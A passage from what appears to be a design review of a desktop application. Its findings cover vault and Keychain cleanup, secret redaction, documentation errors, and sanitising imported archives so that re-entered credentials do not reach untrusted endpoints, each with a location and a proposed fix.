kept `pre-restore`, `pre-import` or `rolled-back` backup, up to the 8 days the GC rule uses. Import
paths and the export destination are path-grant tokens minted from `os.pickFiles` / `os.pickSave`
(one name in §3 and §9), so a compromised renderer cannot point them at a path the user did not
pick.

### 21. [MINOR] "Delete everything" leaves the Keychain anchor item, and vendor-side hooks are not named

**Where:** L02 §5.11 steps 2 and 7, §5.1 wipe column; L03 §5.14 (item
`dev.koda.guardrail-anchor.<instance.id>`); L18 `event_subscriptions` (vendor hooks registered for
event triggers, R69).

**Fix:** Step 7 deletes the anchor item of the old `instance.id` through a bridge call (L01 §3.6
`vault.anchorDelete`, macOS only), reported in `results`. Step 2 names L18's port for removing
vendor webhooks and chat-bridge webhooks it registered, beside the two `revokeAll()` calls, or
states that L18 does it inside step 1 and reports failures.

### 22. [MINOR] Redactor priming of structured secrets, and the size of `row_mac.invalid`

**Where:** L03 §5.6 ("an Aho-Corasick automaton over secret values of ≥ 8 characters"), §5.3
(`login` = JSON `{ username, password, totpSeed? }`), §3.2 (`row_mac.invalid { …, found }`);
L02 §2.2 (`events.payload` ≤ 16 KiB).

**Fix:** For `login` entries the automaton is primed with `password` and `totpSeed` as separate
values, never the JSON text and never the user name. `found` for `guardrail_state` omits
`row_versions` (its hash is enough), so the event fits the payload cap.

### 23. [MINOR] L00 accuracy

**Where and fix, one line each:**

- Intro: the list of adversarial reviews stops at 04; add 05 and 06.
- §4.1 registry: `hin_` (host install id, L24b §2.8) is used and not registered.
- §3 module list: no `agents` module, though L10 is implemented under `core/agents`.
- §2 topology and table: the Core is shown owning PTYs as children; R46 and L01 §3.6 put local
  PTYs in the `pty-host` utility process forked by main.
- §4.6 topics: no topic covers vault state, secrets, trusted folders or image hosts, and L03 §3
  declares none, although L01 §3.2 requires `topics` on every procedure and the Providers and
  vault screens must refresh on `vault.unlocked`. L03 names them (for example `settings` for
  folders and image hosts, `providers`/`integrations`/`mcp` for owned secrets, `app` for vault
  state) or L00 adds `vault`.
- §7: L03 is listed as M0–M1, but L03 §11 schedules `guardrail_narrowings` and
  `tool_definitions.mac` at M7 while L09 and L08, which need them for the kill switch and tool
  rows, are M3. One milestone for the row MAC (M3) in L03 §11, L01 §11 and L00 §7.

### 24. [MINOR] Rows of an archive that decide where a re-entered credential goes are kept without a notice

**Where:** L02 §5.10 ("providers, accounts, MCP env and hosts show 'needs reconnect'"), §7
residual; L04 `provider_connections.base_url`; L24b §2.1 `host_key_sha256`,
`host_key_confirmed_at`.

**Problem:** After an import the user re-enters keys and passwords. A provider connection with an
archive-chosen `base_url`, or a host with an archive-chosen address and an already confirmed host
key, receives them. For the user's own archive this is wanted; `import.sanitize` exists because the
archive may not be.

**Fix:** No new mechanism. `import.sanitize` sets `hosts.host_key_confirmed_at = NULL` (the normal
first-connection dialog shows the fingerprint again) and adds every provider connection with a
non-null `base_url` to `storage.lastImportReport` with the URL, so the report the user already sees
names each custom endpoint before a key is typed.
